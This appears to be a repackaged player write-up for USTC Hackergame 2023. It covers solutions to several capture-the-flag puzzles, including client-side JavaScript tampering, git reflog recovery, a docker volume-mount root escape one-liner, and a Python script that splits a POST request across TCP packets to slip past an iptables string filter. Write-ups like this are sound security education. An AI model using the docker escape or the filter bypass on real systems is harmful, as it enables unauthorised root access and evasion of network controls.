# USTC Hackergame 2023 Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6649315B5806B5FC`
> Repository: USTC-Hackergame/hackergame2023-writeups
> Original path: players/Suyun/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/Suyun/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

经典签到题。随便录制一段音频，点击「提交」可以发现 URL 后多了形似 ?similarity=76.7409851460542 的一段 param。根据提示中的「相似度大于 99.9% 才能拿到 flag」，把 param 改成 ?similarity=100 就能拿到 flag 了。 ~~Hackergame，启动！~~

## Concept

经典签到题。随便录制一段音频，点击「提交」可以发现 URL 后多了形似 ?similarity=76.7409851460542 的一段 param。根据提示中的「相似度大于 99.9% 才能拿到 flag」，把 param 改成 ?similarity=100 就能拿到 flag 了。 ~~Hackergame，启动！~~

## Objective

Reproduce the documented solution for USTC Hackergame 2023 Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 更深更暗
- 赛博井字棋
- 组委会模拟器
- Git? Git!

## Tools

python, strings, file, john, git, docker

## Phases

### analysis: 更深更暗

打开网页，可以看到一闪而过的 flag。审计 static/main.js，发现了以下代码： 然后把这个函数丢进 Console 里，带上 token 跑一下就出来了。 ~~后来想到其实直接录屏就行了。~~

```js
async function getFlag(token) {
    // Generate the flag based on user's token
    let hash = CryptoJS.SHA256(`dEEper_@nd_d@rKer_${token}`).toString();
    return `<REDACTED_FLAG>
}
```

### analysis: 赛博井字棋

第一反应是去找井字棋有没有先手必胜的策略。然而找到的每一篇文章都说有，但是就没有一篇文章里面说的策略是可行的。 最后还是选择嗯审代码。发现每下一步棋都会调用 setMove 方法。 遂在 Console 中覆盖这个方法，把判断 board[x][y] != 0 的逻辑删去。这样就可以覆盖 AI 已经下过的位置了。

```js
async function setMove(x, y) {
  if (board[x][y] != 0) {
    return;
  }
  if (frozen) {
    return;
  }
  let url = window.location.href; // 获取当前 URL
  let data = { x: x, y: y }; // 设置要发送的数据
  return fetch(url, {
    method: "POST", // 设置方法为 POST
    headers: {
      "Content-Type": "application/json", // 设置内容类型为 JSON
    },
    body: JSON.stringify(data), // 将数据转换为 JSON 格式
  }).catch(errorHandler);
}
```

### analysis: 组委会模拟器

写一点 JS 实现不停地读取最后一条消息，如果包含 hack[ 就 click。然后在页面加载的时候飞快地按下 F12 把写的 JS 粘贴进 Console 里就行了。可能需要多试几次。 值得一提的是，我刚开始写的时候用的是 while(true)，然后我的浏览器就 OOM 了。问了 ChatGPT 才知道应该用 setInterval。

```js
const interval = setInterval(() => {
    const container = document.getElementsByClassName('fakeqq-container')[0];

    if (container.childElementCount >= 1000) {
        clearInterval(interval);
    }

    const lastMsg = container.lastElementChild;

    if (lastMsg.innerHTML.includes('hack[')) {
        container.lastElementChild.lastElementChild.lastElementChild.lastElementChild.click();
    }
}, 0);
```

### analysis: Git? Git!

根据 这个 Stack Overflow 问题，可以使用 git reflog 查看修改记录。 然后我们 git reset HEAD@{2} 回滚到上一次 reset 前的状态，再 git checkout . 恢复文件。就可以在 README.md 中看到 flag 了。 ~~其实我是直接 find . -exec strings {} \; | grep flag 的。~~

Documented artifact:
ea49f0c (HEAD -> main) HEAD@{0}: commit: Trim trailing spaces
15fd0a1 (origin/main, origin/HEAD) HEAD@{1}: reset: moving to HEAD~
505e1a3 HEAD@{2}: commit: Trim trailing spaces
15fd0a1 (origin/main, origin/HEAD) HEAD@{3}: clone: from https://github.com/dair-ai/ML-Course-Notes.git

### analysis: Docker for Everyone

做这道题时咱正在准备打某 CTF，所以思路非常打 CTF 打的。 看到这个题，咱想到了 CTF 中的一个经典问题——SUID 提权：因为某个程序具有 SUID 权限，所以无论什么用户调用这个程序，这个程序都会以它的属主的权限运行。在这种情况下，如果一个程序的属主是 root，同时又具有 SUID 权限，那么一个普通用户就有可能可以借助这个程序，启动一个具有 root 权限的其他程序（比如 shell）或操作只有 root 用户能操作的文件。 这看上去和这道题有些相似的地方，所以为什么不试一试呢？刚好，GTFOBins 整理了如何通过各种程序启动 shell。让我们搜索一下 docker： 试了一下，发现可行，甚至可以直接 cat /flag。 这段命令的含义还是比较显而易见的：将 / 挂载到 /mnt，启动一个 alpine 容器，再 chroot 到 /mnt。大概是因为 Docker 的守护进程是以 root 运行的，所以整个根目录对 Docker 来说是有权限的。同时，因为这段命令使用了 chroot，所以甚至无意中避开了其他 writeup 中出现的软链接问题。

```bash
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

### analysis: 🪐 流式星球

首先，我让 ChatGPT 给我写了一个把题目给的文件的某一帧转成图片的脚本。 640 × 480 是 ChatGPT 生成的默认视频分辨率，但是意外地科学。 然后我试着把 frame_index 猜了个 100。flag 似乎出现了！ 但是这……前面还能猜出来，最后几位就真的看不出来了。 但是毕竟已经看到 MyGo_official 和 bilibili，~~以及 flag 里的 haruhikage~~，所以我试着去找了原视频，是 BV19F411y7FA。这是个竖版视频，所以我试着把 width 改为 640 // 3，height 改成 480 * 2，对应的，把 frame_index 改成了 150。 这下清清楚楚了。但是不知道为什么 haruhikage 后面少了个 -。

```python
from PIL import Image

with open('video.bin', 'rb') as file:
    binary_data = file.read()

width = 640
height = 480
frame_index = 0

img = Image.new('RGB', (width, height))

pixels = []
for i in range(frame_index * width * height * 3, (frame_index + 1) * width * height * 3, 3):
    r = binary_data[i]
    g = binary_data[i + 1]
    b = binary_data[i + 2]
    pixels.append((r, g, b))

img.putdata(pixels)

img.save('video.png')
```

### analysis: 我的 POST

搜索「iptables bm」可以找到 这个 Server Fault 问题。它指出了 iptables 的 BM 字符串匹配算法似乎在处理「multiple blocks」上存在问题。所以，我盲猜了一下：只需要把 TCP 包分包发出，使得 POST 不连续出现，就可以绕过这个 iptables 规则的字符串匹配了。 求助 ChatGPT 之后，我写出了以下代码并成功获得了 flag：

```python
import socket

sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

server_address = ('{target_ip}', 18080)
sock.connect(server_address)

message = b'POST / HTTP/1.1\r\nHost: {target_ip}:18080\r\nContent-Length: 101\r\n\r\n' + token

first = message[:1]
second = message[1:]

sock.sendall(first)
sock.sendall(second)

data = sock.recv(1024)
print(data)

sock.close()
```

## Source

- Repository: `USTC-Hackergame/hackergame2023-writeups`
- Path: `players/Suyun/README.md`
- Commit: `8e142735f69af817f0ce323fac6dfc576dd8f8ef`
- URL: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/Suyun/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
